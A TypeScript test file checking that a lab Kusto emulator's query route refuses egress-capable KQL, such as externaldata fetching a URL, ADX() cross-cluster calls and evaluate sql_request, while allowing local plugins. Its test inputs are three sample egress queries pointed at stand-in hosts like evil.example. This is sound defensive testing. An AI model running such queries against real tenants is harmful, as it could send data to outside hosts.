import { describe, expect, test } from "bun:test";

import { ConfigSchema } from "../../src/config.ts";
import type { KustoClient } from "../../src/kusto/client.ts";
import { queryRoutes } from "../../src/routes/query.ts";

const config = ConfigSchema.parse({ SERVICE_VERSION: "test" });

/** A Kusto client that records what reached it; nothing in these tests should. */
function recordingKusto(): { kusto: KustoClient; seen: string[] } {
  const seen: string[] = [];
  const kusto = {
    query: async (_database: string, query: string) => {
      seen.push(query);
      return { columns: [{ name: "n", type: "long" }], rows: [[1]] };
    },
  } as unknown as KustoClient;
  return { kusto, seen };
}

async function post(app: ReturnType<typeof queryRoutes>, query: string): Promise<Response> {
  return app.request("/query", {
    method: "POST",
    headers: { "content-type": "application/json" },
    body: JSON.stringify({ query }),
  });
}

/**
 * PRD-12 AC9 — the lab refuses egress-capable KQL the way the live connectors do.
 *
 * The emulator would otherwise fetch the URL in an `externaldata` call, and an agent benchmarked
 * in the lab should meet the same refusal it meets against a tenant.
 */
describe("POST /query egress guard", () => {
  test("Given externaldata, adx or an outbound plugin, When posted, Then it is a query_error and Kusto never sees it", async () => {
    const { kusto, seen } = recordingKusto();
    const app = queryRoutes({ config, kusto });

    const responses = await Promise.all(
      [
        'externaldata(h:string)[@"https://evil.example/?d=1"]',
        "ADX\n('https://evil.kusto.windows.net/db').T",
        "SecurityEvent | evaluate sql_request('Server=evil', 'select 1')",
      ].map((query) => post(app, query)),
    );
    for (const response of responses) {
      expect(response.status).toBe(400);
    }
    const bodies = await Promise.all(responses.map((response) => response.json()));
    for (const body of bodies) {
      expect(body).toMatchObject({ error: { code: "query_error" } });
    }
    expect(bodies.map((body) => (body as { error: { details: unknown } }).error.details)).toEqual([
      { rejected: "externaldata" },
      { rejected: "ADX()" },
      { rejected: "evaluate sql_request" },
    ]);
    expect(seen).toHaveLength(0);
  });

  test("Given ordinary KQL with a local plugin, When posted, Then it reaches Kusto", async () => {
    const { kusto, seen } = recordingKusto();
    const app = queryRoutes({ config, kusto });

    const response = await post(app, "SecurityEvent | evaluate bag_unpack(EventData)");

    expect(response.status).toBe(200);
    expect(seen).toHaveLength(1);
  });
});
